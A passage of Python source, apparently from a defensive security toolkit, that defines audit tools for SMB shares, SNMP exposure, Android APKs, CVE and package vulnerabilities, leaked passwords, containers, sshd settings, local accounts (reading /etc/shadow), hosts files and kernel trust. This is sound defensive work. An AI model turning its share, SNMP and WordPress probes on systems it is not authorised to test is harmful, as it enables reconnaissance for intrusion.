    return f"{len(rows)} SUID/SGID programs, {flagged} worth a look\n\n" + table(rows, ("bits", "mode", "path", "note"))

@tool("smb-shares", "cellar", "Shared folders", "security", "Windows and Samba shares a server offers to anyone without a password, and which ones can be read",
      line("target", "Server (NAS, PC, Pi)"), choice(*PERMISSION), network=True)
def smb_shares(target, allowed):
    _allowed(allowed)
    host = _host(target)
    raw = call("smbclient", ["-L", f"//{host}", "-N", "-g", "-t", "10"], timeout=60, ok_codes=(0, 1))
    if "NT_STATUS_ACCESS_DENIED" in raw or "NT_STATUS_LOGON_FAILURE" in raw:
        return f"{host} refuses to list shares without a password: good"
    if "NT_STATUS_" in raw and "|" not in raw:
        err = re.search(r"NT_STATUS_\w+", raw)
        raise ToolError(f"{host}: {err.group(0) if err else 'no SMB answer'} (is file sharing on, port 445 open?)")
    shares = [ln.split("|") for ln in raw.splitlines() if ln.startswith(("Disk|", "IPC|", "Printer|"))]
    rows, readable = [], []
    for kind, name, comment, *_ in shares:
        access = "-"
        if kind == "Disk" and not name.endswith("$"):
            probe = call("smbclient", [f"//{host}/{name}", "-N", "-t", "10", "-c", "ls"], timeout=30, ok_codes=(0, 1))
            access = "READABLE by anyone" if re.search(r"^\s+\.\s+D", probe, re.MULTILINE) or "blocks of size" in probe else "password needed"
            if access.startswith("READABLE"):
                readable.append(name)
        rows.append((name, kind, comment[:50], access))
    out = f"{len(rows)} shares listed without a password on {host}\n\n" + table(rows, ("share", "type", "comment", "guest access"))
    if readable:
        out += f"\n\n! anyone on the network can read: {', '.join(readable)}"
    return out

@tool("snmp", "chatter", "SNMP exposure", "security", "Whether a router, printer or NAS answers SNMP with a community string, and what it tells",
      line("target", "Device"), line("community", "Community string", "public"), choice(*PERMISSION), network=True)
def snmp_check(target, community, allowed):
    _allowed(allowed)
    host = _host(target)
    c = required(community, "community")
    if c.startswith("-"):
        raise ToolError("A community string cannot start with -")
    raw = call("snmpwalk", ["-v2c", "-c", c, "-t", "2", "-r", "1", "-On", host, "1.3.6.1.2.1.1"], timeout=30, ok_codes=(0, 1, 2))
    names = {".1.3.6.1.2.1.1.1.0": "description", ".1.3.6.1.2.1.1.3.0": "uptime", ".1.3.6.1.2.1.1.4.0": "contact",
             ".1.3.6.1.2.1.1.5.0": "name", ".1.3.6.1.2.1.1.6.0": "location"}
    rows = []
    for ln in raw.splitlines():
        oid, _, val = ln.partition(" = ")
        if oid in names:
            rows.append((names[oid], val.split(": ", 1)[-1].strip('"')[:90]))
    if not rows:
        return f"{host} does not answer SNMP v2c with the community “{c}”: good, or SNMP is off"
    return (f"! {host} answers SNMP with “{c}”: anyone who guesses it can read the device's details\n\n" + table(rows)
            + "\n\nTurn SNMP off if nothing uses it, or switch to SNMPv3 with a password.")

DANGEROUS_PERMS = {"READ_SMS", "SEND_SMS", "RECEIVE_SMS", "READ_CONTACTS", "WRITE_CONTACTS", "READ_CALL_LOG", "WRITE_CALL_LOG", "CALL_PHONE",
                   "RECORD_AUDIO", "CAMERA", "ACCESS_FINE_LOCATION", "ACCESS_BACKGROUND_LOCATION", "READ_PHONE_STATE", "READ_PHONE_NUMBERS",
                   "BIND_ACCESSIBILITY_SERVICE", "SYSTEM_ALERT_WINDOW", "REQUEST_INSTALL_PACKAGES", "BIND_DEVICE_ADMIN", "READ_EXTERNAL_STORAGE",
                   "WRITE_EXTERNAL_STORAGE", "MANAGE_EXTERNAL_STORAGE", "BODY_SENSORS", "PROCESS_OUTGOING_CALLS", "QUERY_ALL_PACKAGES",
                   "BIND_NOTIFICATION_LISTENER_SERVICE", "PACKAGE_USAGE_STATS", "READ_MEDIA_IMAGES", "READ_MEDIA_VIDEO"}

@tool("apk", "droid", "Android app inspector", "security",
      "Package, version, permissions, debuggable and backup flags, packers and obfuscators of an APK; deep mode also finds secrets and URLs",
      path("path", "APK file"), choice("depth", "Depth", "quick: manifest and packers", "deep: also secrets and URLs (decompiles, slow)"))
def apk_inspect(path, depth):
    p = file(path, 500_000_000)
    badging = call("aapt", ["dump", "badging", str(p)], timeout=120)
    tree = call("aapt", ["dump", "xmltree", str(p), "AndroidManifest.xml"], timeout=120)
    pkg = re.search(r"package: name='([^']*)' versionCode='([^']*)' versionName='([^']*)'", badging)
    sdk = re.search(r"sdkVersion:'(\d+)'", badging)
    target = re.search(r"targetSdkVersion:'(\d+)'", badging)
    label = re.search(r"application-label:'([^']*)'", badging)
    perms = sorted({m.split(".")[-1] for m in re.findall(r"uses-permission: name='([^']+)'", badging)})
    danger = [x for x in perms if x in DANGEROUS_PERMS]
    flags = []
    if "application-debuggable" in badging or re.search(r"debuggable\([^)]*\)=\(type 0x12\)0xffffffff", tree):
        flags.append("debuggable (anyone with USB can attach a debugger)")
    if not re.search(r"allowBackup\([^)]*\)=\(type 0x12\)0x0\b", tree):
        flags.append("backup allowed (adb backup can copy its data)")
    if re.search(r"usesCleartextTraffic\([^)]*\)=\(type 0x12\)0xffffffff", tree):
        flags.append("cleartext HTTP allowed")
    exported = len(re.findall(r"exported\([^)]*\)=\(type 0x12\)0xffffffff", tree))
    rows = [("app", label.group(1) if label else "?"), ("package", pkg.group(1) if pkg else "?"),
            ("version", f"{pkg.group(3) or 'not set'} (code {pkg.group(2) or 'not set'})" if pkg else "?"),
            ("min / target SDK", f"{sdk.group(1) if sdk else 'not set'} / {target.group(1) if target else 'not set'}"),
            ("permissions", f"{len(perms)}, {len(danger)} sensitive"), ("exported components", exported)]
    try:
        doc = json.loads(call("apkid", ["-j", str(p)], timeout=300))
        found = Counter()
        for f in doc.get("files", []):
            for kind, items in (f.get("matches") or {}).items():
                for it in items:
                    found[f"{kind}: {it}"] += 1
        rows.append(("APKiD", ", ".join(found) or "nothing special"))
    except ToolError as e:
        rows.append(("APKiD", f"skipped ({str(e).split('.')[0]})"))
    out = table(rows)
    if flags:
        out += "\n\n" + "\n".join("! " + f for f in flags)
    if danger:
        out += "\n\nSensitive permissions: " + ", ".join(danger)
    if depth.startswith("deep"):
        with tempfile.TemporaryDirectory() as d:
            res = Path(d) / "leaks.json"
            call("apkleaks", ["-f", str(p), "-o", str(res), "--json"], timeout=1800)
            try:
                leaks = json.loads(res.read_text())
            except (OSError, json.JSONDecodeError):
                leaks = {}
        items = leaks.get("results", []) if isinstance(leaks, dict) else []
        lrows = [(r.get("name", "?"), m[:90]) for r in items for m in (r.get("matches") or [])[:15]]
        out += "\n\n" + (f"{len(lrows)} secrets and URLs inside\n\n" + table(lrows, ("kind", "value")) if lrows else "No secrets or URLs found")
    return out

def _get_json(url: str, *, data: bytes | None = None, max_bytes: int = 5_000_000, headers: dict | None = None):
    import urllib.error
    import urllib.request

    req = urllib.request.Request(url, data=data, headers={"User-Agent": "ego (+https://github.com/Botirocky/ego)",
                                                         **({"Content-Type": "application/json"} if data else {}), **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            body = r.read(max_bytes)
    except urllib.error.HTTPError as e:
        if e.code == 404:
            return None
        if e.code in (403, 429, 503):
            raise ToolError(f"{urlsplit(url).hostname} is rate limiting: wait half a minute and try again") from None
        raise ToolError(f"{urlsplit(url).hostname} answered HTTP {e.code}") from None
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        raise ToolError(f"Unreachable: {urlsplit(url).hostname} ({getattr(e, 'reason', e)})") from None
    try:
        return json.loads(body)
    except json.JSONDecodeError:
        return body.decode(errors="replace")

@tool("cve", "bulletin", "CVE details", "security", "What a CVE is, how severe, whether it is exploited in the wild (CISA KEV) and how likely (EPSS)",
      line("cve", "CVE ID, e.g. CVE-2024-3094"), network=True)
def cve_details(cve):
    cid = required(cve, "CVE ID").upper().strip()
    if not re.fullmatch(r"CVE-\d{4}-\d{4,7}", cid):
        raise ToolError("A CVE ID looks like CVE-2024-3094")
    nvd = _get_json(f"https://services.nvd.nist.gov/rest/json/cves/2.0?cveId={cid}")
    vulns = (nvd or {}).get("vulnerabilities", []) if isinstance(nvd, dict) else []
    if not vulns:
        raise ToolError(f"{cid} is not in the NVD (reserved, rejected or mistyped)")
    c = vulns[0]["cve"]
    desc = next((d["value"] for d in c.get("descriptions", []) if d.get("lang") == "en"), "")
    rows = [("id", cid), ("status", c.get("vulnStatus", "?")), ("published", c.get("published", "")[:10])]
    metrics = c.get("metrics", {})
    for key, label in (("cvssMetricV40", "CVSS 4.0"), ("cvssMetricV31", "CVSS 3.1"), ("cvssMetricV30", "CVSS 3.0"), ("cvssMetricV2", "CVSS 2")):
        if metrics.get(key):
            m = metrics[key][0]["cvssData"]
            sev = m.get("baseSeverity") or metrics[key][0].get("baseSeverity", "")
            rows.append((label, f"{m.get('baseScore')} {sev}  {m.get('vectorString', '')}"))
            break
    cwes = sorted({d["value"] for w in c.get("weaknesses", []) for d in w.get("description", []) if d.get("value", "").startswith("CWE")})
    if cwes:
        rows.append(("weakness", ", ".join(cwes)))
    epss = _get_json(f"https://api.first.org/data/v1/epss?cve={cid}")
    if isinstance(epss, dict) and epss.get("data"):
        e = epss["data"][0]
        rows.append(("EPSS", f"{float(e['epss']) * 100:.2f}% chance of exploitation in 30 days (higher than {float(e['percentile']) * 100:.0f}% of CVEs)"))
    kev = _get_json("https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json", max_bytes=20_000_000)
    hit = next((k for k in (kev or {}).get("vulnerabilities", []) if k.get("cveID") == cid), None) if isinstance(kev, dict) else None
    if hit:
        rows.append(("CISA KEV", f"EXPLOITED IN THE WILD · listed {hit.get('dateAdded')} · ransomware use: {hit.get('knownRansomwareCampaignUse', '?')}"))
        rows.append(("required action", hit.get("requiredAction", "")[:100]))
    elif isinstance(kev, dict):
        rows.append(("CISA KEV", "not listed as exploited"))
    refs = [r["url"] for r in c.get("references", [])][:6]
    return table(rows) + f"\n\n{desc}" + ("\n\nReferences\n" + "\n".join(refs) if refs else "")

@tool("osv", "oracle", "Package vulnerabilities", "security", "Known vulnerabilities of one package version from OSV.dev (PyPI, npm, crates.io, Go, Maven and more)",
      line("name", "Package name"), line("version", "Version"),
      choice("ecosystem", "Ecosystem", "PyPI", "npm", "crates.io", "Go", "Maven", "RubyGems", "Packagist", "NuGet", "Pub", "Hex", "Debian", "Alpine"),
      network=True)
def osv_query(name, version, ecosystem):
    body = json.dumps({"package": {"name": required(name, "package"), "ecosystem": ecosystem}, "version": required(version, "version")}).encode()
    doc = _get_json("https://api.osv.dev/v1/query", data=body)
    vulns = (doc or {}).get("vulns", []) if isinstance(doc, dict) else []
    if not vulns:
        return f"No known vulnerabilities for {name} {version} ({ecosystem})"
    rows = []
    for v in vulns:
        cves = [a for a in v.get("aliases", []) if a.startswith("CVE-")]
        fixed = sorted({e["fixed"] for a in v.get("affected", []) for r in a.get("ranges", []) if r.get("type") != "GIT"
                        for e in r.get("events", []) if "fixed" in e})
        sev = (v.get("database_specific") or {}).get("severity", "")
        rows.append((v.get("id"), ", ".join(cves[:2]) or "-", sev or "-", ", ".join(fixed[:3]) or "no fix", (v.get("summary") or v.get("details", ""))[:60]))
    rows.sort(key=lambda r: _sev(r[2]))
    return f"{len(rows)} known vulnerabilities in {name} {version}\n\n" + table(rows, ("id", "CVE", "severity", "fixed in", "summary"))

@tool("pwned-password", "breach", "Leaked password check", "security",
      "Whether a password appears in known data breaches (Have I Been Pwned); only 5 characters of its SHA-1 hash leave this computer",
      line("password", "Password"), network=True)
def pwned_password(password):
    import hashlib

    pw = password
    if not pw:
        raise ToolError("Missing: password")
    digest = hashlib.sha1(pw.encode()).hexdigest().upper()
    body = _get_json(f"https://api.pwnedpasswords.com/range/{digest[:5]}", headers={"Add-Padding": "true"})
    text_ = body if isinstance(body, str) else ""
    count = next((int(c) for suffix, _, c in (ln.strip().partition(":") for ln in text_.splitlines()) if suffix == digest[5:]), 0)
    if count:
        return f"FOUND in {count:,} breaches. Do not use this password anywhere; change it wherever you used it."
    return "Not found in any known breach. That alone does not make it strong: check it with the password strength tool too."

@tool("clamav", "antidote", "Virus scan", "security", "Scans a file or folder for known malware with ClamAV; nothing is uploaded anywhere",
      path("target", "File or folder"))
def clamav_scan(target):
    t = Path(required(target, "file or folder")).expanduser()
    if not t.exists():
        raise ToolError(f"No such file or folder: {t}")
    try:
        raw = call("clamscan", ["-r", "-i", "--stdout", "--max-filesize=200M", "--max-scansize=400M", str(t)], timeout=3600, ok_codes=(0, 1))
    except ToolError as e:
        if "database" in str(e).lower():
            raise ToolError("ClamAV has no virus definitions yet: run sudo freshclam once") from None
        raise
    hits = [ln.rsplit(": ", 1) for ln in raw.splitlines() if ln.endswith(" FOUND")]
    summary = dict(ln.split(": ", 1) for ln in raw.splitlines() if ": " in ln and not ln.endswith(" FOUND") and not ln.startswith("/"))
    head = table([(k, v) for k, v in summary.items() if k in ("Known viruses", "Engine version", "Scanned files", "Infected files", "Data scanned", "Time")])
    if not hits:
        return "Clean: no known malware\n\n" + head
    rows = [(h[0], h[1].removesuffix(" FOUND")) for h in hits]
    return f"! {len(rows)} infected files\n\n" + table(rows, ("file", "malware")) + "\n\n" + head

@tool("wordpress", "pulpit", "WordPress check", "security", "WordPress version, theme, plugins, exposed backups and readme files of your site, with WPScan (passive, no user enumeration)",
      line("url", "WordPress site"), choice(*PERMISSION), network=True)
def wordpress_scan(url, allowed):
    _allowed(allowed)
    u = _url(url)
    args = ["--url", u, "--format", "json", "--no-banner", "--plugins-detection", "passive", "--enumerate", "vp,vt,tt,cb,dbe"]
    if os.environ.get("WPSCAN_API_TOKEN"):
        args += ["--api-token", os.environ["WPSCAN_API_TOKEN"]]
    raw = call("wpscan", args, timeout=1800, ok_codes=tuple(range(10)))
    try:
        doc = json.loads(raw[raw.find("{"):])
    except (json.JSONDecodeError, ValueError):
        raise ToolError("WPScan returned no readable result") from None
    if doc.get("scan_aborted"):
        raise ToolError(f"WPScan stopped: {doc['scan_aborted'][:200]}")
    ver = doc.get("version") or {}
    theme = doc.get("main_theme") or {}
    rows = [("WordPress", f"{ver.get('number', 'unknown')} ({ver.get('status', '?')})"),
            ("theme", f"{theme.get('slug', '?')} {((theme.get('version') or {}).get('number') or '')}".strip())]
    plugins = [(slug, (p.get("version") or {}).get("number") or "?", "outdated" if p.get("outdated") else "", len(p.get("vulnerabilities") or []))
               for slug, p in (doc.get("plugins") or {}).items()]
    found = [(f.get("type", ""), f.get("to_s", "")[:100]) for f in doc.get("interesting_findings") or []]
    vulns = [(v.get("title", "")[:90],) for v in (ver.get("vulnerabilities") or [])]
    out = table(rows)
    if plugins:
        out += f"\n\n{len(plugins)} plugins\n" + table(plugins, ("plugin", "version", "", "known vulns"))
    if found:
        out += "\n\nInteresting findings\n" + table(found, ("kind", "finding"))
    if vulns:
        out += "\n\nCore vulnerabilities\n" + table(vulns, ("title",))
    if not any(p[3] for p in plugins) and not vulns:
        out += "\n\nVulnerability data needs a free WPScan API token (WPSCAN_API_TOKEN in the environment)."
    return out

@tool("docker-audit", "harbor", "Container audit", "security",
      "Running containers that are privileged, run as root, use the host network, mount the Docker socket or publish ports to everyone",
      line("host", "Docker host (empty = this machine, or ssh://user@server)", ""))
def docker_audit(host):
    h = host.strip()
    if h and not re.fullmatch(r"(ssh://[\w.@-]+(:\d+)?|tcp://[\w.-]+:\d+|unix:///[\w./-]+)", h):
        raise ToolError("Host looks like ssh://user@server, tcp://host:2375 or unix:///run/docker.sock")
    base = ["-H", h] if h else []
    try:
        ids = call("docker", [*base, "ps", "-q"], timeout=60).split()
    except ToolError as e:
        if "connect" in str(e).lower() or "daemon" in str(e).lower():
            raise ToolError("Docker is not running here (or your user may not use it): start it, or give an ssh:// host") from None
        raise
    if not ids:
        return "No running containers"
    doc = json.loads(call("docker", [*base, "inspect", *ids], timeout=120))
    rows, issues = [], Counter()
    for c in doc:
        hc, cfg = c.get("HostConfig", {}), c.get("Config", {})
        name = c.get("Name", "").lstrip("/")
        notes = []
        if hc.get("Privileged"):
            notes.append("PRIVILEGED")
        if (cfg.get("User") or "root") in ("", "root", "0", "0:0"):
            notes.append("root")
        if hc.get("NetworkMode") == "host":
            notes.append("host network")
        if hc.get("PidMode") == "host":
            notes.append("host PID")
        caps = [x for x in hc.get("CapAdd") or [] if x in ("SYS_ADMIN", "NET_ADMIN", "SYS_PTRACE", "ALL", "SYS_MODULE", "DAC_READ_SEARCH")]
        if caps:
            notes.append("caps " + ",".join(caps))
        mounts = [m.get("Source", "") for m in c.get("Mounts", [])]
        if any(m.endswith("docker.sock") for m in mounts):
            notes.append("DOCKER SOCKET (root on the host)")
        if any(m in ("/", "/etc", "/root", "/var/run", "/proc", "/sys") for m in mounts):
            notes.append("mounts a host system folder")
        public = sorted({f"{b.get('HostPort')}" for p, bs in (hc.get("PortBindings") or {}).items() for b in bs or []
                         if b.get("HostIp") in ("", "0.0.0.0", "::")})
        if public:
            notes.append("ports on all interfaces: " + ",".join(public[:6]))
        if (hc.get("RestartPolicy") or {}).get("Name") in ("", "no"):
            notes.append("no restart policy")
        for n in notes:
            issues[n.split(":")[0].split(" (")[0]] += 1
        rows.append((name[:28], cfg.get("Image", "")[:34], ", ".join(notes) or "ok"))
    rows.sort(key=lambda r: (r[2] == "ok", -sum(w in r[2] for w in ("PRIVILEGED", "SOCKET", "host")), r[0]))
    summary = ", ".join(f"{n} {k}" for k, n in issues.most_common()) or "nothing risky"
    return f"{len(rows)} running containers · {summary}\n\n" + table(rows, ("container", "image", "findings"))

SSHD_RULES = [
    ("permitrootlogin", lambda v: v in ("no", "prohibit-password", "without-password"), "prohibit-password", "root can log in with a password"),
    ("passwordauthentication", lambda v: v == "no", "no", "passwords can be guessed: use keys"),
    ("kbdinteractiveauthentication", lambda v: v == "no", "no", "keyboard-interactive is another password path"),
    ("permitemptypasswords", lambda v: v == "no", "no", "accounts without a password could log in"),
    ("x11forwarding", lambda v: v == "no", "no", "X11 forwarding widens the attack surface"),
    ("maxauthtries", lambda v: v.isdigit() and int(v) <= 4, "3", "many guesses per connection"),
    ("pubkeyauthentication", lambda v: v == "yes", "yes", "keys are the safe way in"),
    ("allowagentforwarding", lambda v: v == "no", "no", "a root user on the server can use your forwarded agent"),
    ("logingracetime", lambda v: v.rstrip("s").isdigit() and int(v.rstrip("s")) <= 60, "30", "slow logins tie up connections"),
]
SSHD_DEFAULTS = {"permitrootlogin": "prohibit-password", "passwordauthentication": "yes", "kbdinteractiveauthentication": "yes",
                 "permitemptypasswords": "no", "x11forwarding": "no", "maxauthtries": "6", "pubkeyauthentication": "yes",
                 "allowagentforwarding": "yes", "logingracetime": "120", "port": "22"}

@tool("sshd-config", "gatehouse", "SSH server settings", "security", "The SSH server settings of this machine (or a pasted sshd_config) against a hardened baseline",
      text("data", "sshd_config text (empty = read /etc/ssh/sshd_config)"))
def sshd_config(data):
    from pathlib import Path as P

    if data.strip():
        texts = [data]
    else:
        main = P("/etc/ssh/sshd_config")
        if not main.is_file():
            raise ToolError("No /etc/ssh/sshd_config here: paste the file's text")
        texts = [main.read_text(errors="replace")]
        for inc in sorted(P("/etc/ssh/sshd_config.d").glob("*.conf")) if P("/etc/ssh/sshd_config.d").is_dir() else []:
            try:
                texts.insert(0, inc.read_text(errors="replace"))
            except OSError:
                continue
    conf = {}
    for t in texts:
        for ln in t.splitlines():
            ln = ln.split("#", 1)[0].strip()
            if not ln or ln.lower().startswith("match "):
                if ln.lower().startswith("match "):
                    break
                continue
            k, _, v = ln.partition(" ")
            conf.setdefault(k.lower(), v.strip().lower())
    rows, weak = [], 0
    for key, ok, want, why in SSHD_RULES:
        v = conf.get(key, SSHD_DEFAULTS.get(key, ""))
        good = ok(v)
        weak += not good
        rows.append((key, v + ("" if key in conf else " (default)"), "ok" if good else f"WEAK → {want}", "" if good else why))
    extra = [("port", conf.get("port", "22")), ("allowed users", conf.get("allowusers") or conf.get("allowgroups") or "everyone")]
    return (f"{len(SSHD_RULES) - weak} of {len(SSHD_RULES)} settings hardened\n\n" + table(rows, ("setting", "value", "", "why"))
            + "\n\n" + table(extra) + "\n\nFirst file wins in sshd_config.d; test changes with sudo sshd -t before reloading.")

@tool("package-cves", "advisory", "Vulnerable packages", "security", "Installed system packages with known vulnerabilities and whether an update fixes them (arch-audit or debsecan)")
def package_cves():
    from .. import external

    if external.find("arch-audit"):
        raw = call("arch-audit", ["-c"], timeout=300, ok_codes=(0, 1))
        rows = []
        for m in re.finditer(r"Package (\S+) is affected by ([^\n]+?)\. (\w+) risk!(?: Update to (\S+?) from [\w-]+ repos!| Update to (\S+?)!)?", raw):
            cves = m.group(2).split(", ")
            rows.append((m.group(3), m.group(1), m.group(4) or m.group(5) or "no fix yet", f"{len(cves)} · {', '.join(cves[:3])}"))
    elif external.find("debsecan"):
        raw = call("debsecan", ["--format", "detail"], timeout=300)
        rows = []
        for m in re.finditer(r"^(CVE-\S+|TEMP-\S+) (.*?)\n\s+installed: (\S+) (\S+)\n(?:\s+\(.*\)\n)?\s+fixed in: (\S+)", raw, re.MULTILINE):
            rows.append(("?", m.group(3), m.group(5), m.group(1)))
        if not rows:
            rows = [("?", ln.split()[1], "", ln.split()[0]) for ln in raw.splitlines() if ln.startswith("CVE-") and len(ln.split()) > 1]
    else:
        external.need("arch-audit" if external.manager() == "pacman" else "debsecan")
        return ""
    if not rows:
        return "No installed package has a known vulnerability"
    order = {"Critical": 0, "High": 1, "Medium": 2, "Low": 3}
    rows.sort(key=lambda r: (order.get(r[0], 4), r[1]))
    fixable = sum(1 for r in rows if r[2] not in ("no fix yet", ""))
    return (f"{len(rows)} vulnerable packages, {fixable} fixed by an update\n\n" + table(rows, ("risk", "package", "fixed in", "CVEs"))
            + ("\n\nUpdate the system to install the fixes." if fixable else ""))

SYSTEM_SHELLS_OFF = ("nologin", "false", "sync", "shutdown", "halt", "git-shell")
ADMIN_GROUPS = ("wheel", "sudo", "admin", "docker", "lxd", "libvirt", "disk")

@tool("accounts", "roster", "Local accounts", "security",
      "Who can log in to this machine: root-equivalent users, accounts without a password, admin group members and odd home folders",
      text("data", "passwd text (empty = read /etc/passwd)"))
def accounts(data):
    if data.strip():
        passwd, group, shadow = data, "", ""
    else:
        if not Path("/etc/passwd").is_file():
            raise ToolError("No /etc/passwd here (Windows?): paste the file's text")
        passwd = Path("/etc/passwd").read_text(errors="replace")
        group = Path("/etc/group").read_text(errors="replace") if Path("/etc/group").is_file() else ""
        try:
            shadow = Path("/etc/shadow").read_text(errors="replace")
        except OSError:
            shadow = ""
    admins = {}
    for ln in group.splitlines():
        f = ln.split(":")
        if len(f) >= 4 and f[0] in ADMIN_GROUPS:
            for u in filter(None, f[3].split(",")):
                admins.setdefault(u, []).append(f[0])
    empty = {f[0] for f in (ln.split(":") for ln in shadow.splitlines()) if len(f) > 1 and f[1] == ""}
    rows, flagged, logins = [], 0, 0
    for ln in passwd.splitlines():
        f = ln.split(":")
        if len(f) < 7 or not f[2].isdigit():
            continue
        name, pw, uid, home, shell = f[0], f[1], int(f[2]), f[5], f[6]
        can_login = bool(shell) and not shell.endswith(SYSTEM_SHELLS_OFF)
        notes = []
        if uid == 0 and name != "root":
            notes.append("UID 0: a second root")
        if pw == "" or name in empty:
            notes.append("NO PASSWORD")
        elif pw not in ("x", "*") and not pw.startswith("!"):
            notes.append("password hash in passwd")
        if name in admins:
            notes.append("admin via " + ",".join(admins[name]))
        if can_login and 0 < uid < 1000:
            notes.append("service account with a shell")
        if can_login and home in ("/", "/tmp", "/var/tmp", "/dev/shm"):
            notes.append(f"home is {home}")
        logins += can_login
        if not can_login and not notes:
            continue
        flagged += bool(notes)
        rows.append((name, uid, shell.rsplit("/", 1)[-1] or "-", home, ", ".join(notes)))
    rows.sort(key=lambda r: (not r[4], r[1]))
    return f"{logins} accounts can log in, {flagged} worth a look\n\n" + table(rows, ("user", "uid", "shell", "home", "note"))

@tool("world-writable", "loose", "World-writable files", "security",
      "Files and folders any user can change: writable configs, scripts and folders without the sticky bit are how others plant code",
      folder("folder", "Folder", "/etc"))
def world_writable(folder):
    import stat as st

    root = directory(folder)
    if os.name == "nt":
        raise ToolError("Unix permission bits do not exist on Windows")
    rows, seen = [], 0
    for base, dirs, names in os.walk(root, onerror=lambda e: None):
        dirs[:] = [d for d in dirs if os.path.join(base, d) not in ("/proc", "/sys", "/dev", "/run")]
        for n in dirs + names:
            full = os.path.join(base, n)
            try:
                s = os.lstat(full)
            except OSError:
                continue
            seen += 1
            if not (st.S_ISREG(s.st_mode) or st.S_ISDIR(s.st_mode)) or not s.st_mode & st.S_IWOTH:
                continue
            if st.S_ISDIR(s.st_mode):
                if s.st_mode & st.S_ISVTX:
                    continue
                rank, note = 0, "FOLDER WITHOUT STICKY BIT: anyone can replace files in it"
            elif s.st_mode & 0o111:
                rank, note = 0, "EXECUTABLE anyone can rewrite"
            else:
                rank, note = 1, "anyone can rewrite"
            rows.append((rank, st.filemode(s.st_mode), s.st_uid, full, note))
        if seen > 2_000_000 or len(rows) > 500:
            break
    if not rows:
        return f"Nothing under {root} is writable by every user ({seen} entries checked)"
    rows.sort()
    return (f"{len(rows)} world-writable entries under {root}\n\n" + table([r[1:] for r in rows], ("mode", "owner", "path", "note"))
            + "\n\nFix with chmod o-w <path> (folders shared on purpose need chmod +t instead).")

WATCHED_DOMAINS = ("google.", "microsoft.", "windowsupdate.", "apple.", "github.", "paypal.", "facebook.", "amazon.", "bank",
                   "virustotal.", "kaspersky.", "eset.", "avast.", "malwarebytes.", "clamav.", "mozilla.", "archlinux.", "debian.",
                   "ubuntu.", "python.org", "pypi.org", "npmjs.", "anthropic.", "openai.")
LOCAL_NAMES = ("localhost", "localhost.localdomain", "ip6-localhost", "ip6-loopback", "broadcasthost")

@tool("hosts-file", "signpost", "Hosts file", "security",
      "Entries in the hosts file that send well-known sites (updates, banks, antivirus) somewhere else",
      text("data", "hosts text (empty = read this machine's hosts file)"))
def hosts_file(data):
    if data.strip():
        raw, where = data, "pasted text"
    else:
        p = Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32/drivers/etc/hosts" if os.name == "nt" else Path("/etc/hosts")
        if not p.is_file():
            raise ToolError(f"No hosts file at {p}")
        raw, where = p.read_text(errors="replace"), str(p)
    rows, blocked, odd = [], 0, 0
    for ln in raw.splitlines():
        parts = ln.split("#", 1)[0].split()
        if len(parts) < 2:
            continue
        ip, names = parts[0], parts[1:]
        try:
            addr = ipaddress.ip_address(ip.split("%")[0])
        except ValueError:
            rows.append(("broken line", ip, " ".join(names)[:60]))
            odd += 1
            continue
        if addr.is_loopback or addr.is_unspecified or addr.is_multicast:
            blocked += sum(1 for n in names if n not in LOCAL_NAMES and "." in n)
            continue
        watched = [n for n in names if any(w in n.lower() for w in WATCHED_DOMAINS)]
        if watched:
            rows.append(("REDIRECTS A WELL-KNOWN SITE", ip, " ".join(watched)[:60]))
            odd += 1
        elif addr.is_global:
            rows.append(("points to a public address", ip, " ".join(names)[:60]))
            odd += 1
        else:
            rows.append(("local name", ip, " ".join(names)[:60]))
    rows.sort(key=lambda r: r[0] == "local name")
    head = f"{where}: {blocked} names blocked (sent to nowhere), {odd} worth a look"
    return head + ("\n\n" + table(rows, ("", "address", "names")) if rows else "")

TAINT = {0: ("P", "proprietary module loaded"), 1: ("F", "module force-loaded"), 2: ("S", "kernel running on out-of-spec system"),
         3: ("R", "module force-unloaded"), 4: ("M", "machine check (hardware error)"), 5: ("B", "bad page found"),
         6: ("U", "user requested taint"), 7: ("D", "kernel died recently (OOPS/BUG)"), 8: ("A", "ACPI table overridden"),
         9: ("W", "kernel warning issued"), 10: ("C", "staging driver loaded"), 11: ("I", "firmware bug workaround"),
         12: ("O", "out-of-tree module loaded"), 13: ("E", "UNSIGNED module loaded"), 14: ("L", "soft lockup happened"),
         15: ("K", "kernel live-patched"), 16: ("X", "auxiliary taint"), 17: ("T", "built with struct randomization"),
         18: ("N", "in-kernel test loaded")}

def _read(p: str) -> str:
    try:
        return Path(p).read_text(errors="replace").strip()
    except OSError:
        return ""

@tool("kernel-trust", "bastion", "Boot and kernel trust", "security",
      "Secure Boot, kernel lockdown, module signature enforcement and why the kernel is tainted (unsigned or out-of-tree drivers)")
def kernel_trust(root="/"):
    if os.name == "nt":
        raise ToolError("This reads Linux /sys and /proc: on Windows run Confirm-SecureBootUEFI in PowerShell")
    r = Path(root)
    rows = []
    efi = r / "sys/firmware/efi"
    if not efi.is_dir():
        rows.append(("Secure Boot", "legacy BIOS boot: not available"))
    else:
        var = next(iter((efi / "efivars").glob("SecureBoot-*")), None) if (efi / "efivars").is_dir() else None
        try:
            on = var.read_bytes()[-1] == 1 if var else None
        except OSError:
            on = None
        rows.append(("Secure Boot", {True: "on", False: "OFF: any bootloader or kernel can start", None: "unknown"}[on]))
    lock = _read(str(r / "sys/kernel/security/lockdown"))
    mode = re.search(r"\[(\w+)\]", lock)
    rows.append(("lockdown", (mode.group(1) if mode else "not available") + ("" if mode and mode.group(1) != "none" else ": root can still modify the running kernel")))
    sig = _read(str(r / "sys/module/module/parameters/sig_enforce"))
    rows.append(("module signatures", {"Y": "enforced", "N": "not enforced: unsigned modules load"}.get(sig, "unknown")))
    raw = _read(str(r / "proc/sys/kernel/tainted"))
    value = int(raw) if raw.isdigit() else 0
    flags = [TAINT[b] for b in TAINT if value >> b & 1]
    rows.append(("taint", f"{value} " + "".join(f[0] for f in flags) if value else "0 clean"))
    out = table(rows)
    if flags:
        out += "\n\nWhy tainted\n" + table(flags, ("flag", "meaning"))
    mods = []
    if (r / "sys/module").is_dir():
        for m in sorted((r / "sys/module").iterdir()):
            t = _read(str(m / "taint"))
            if t:
                mods.append((m.name, t, ", ".join(desc for f, desc in TAINT.values() if f in t)))
    if mods:
        out += "\n\nModules that taint the kernel\n" + table(mods, ("module", "flags", "meaning"))
    return out

def _unit_scores(raw: str) -> list[tuple[str, float, str]]:
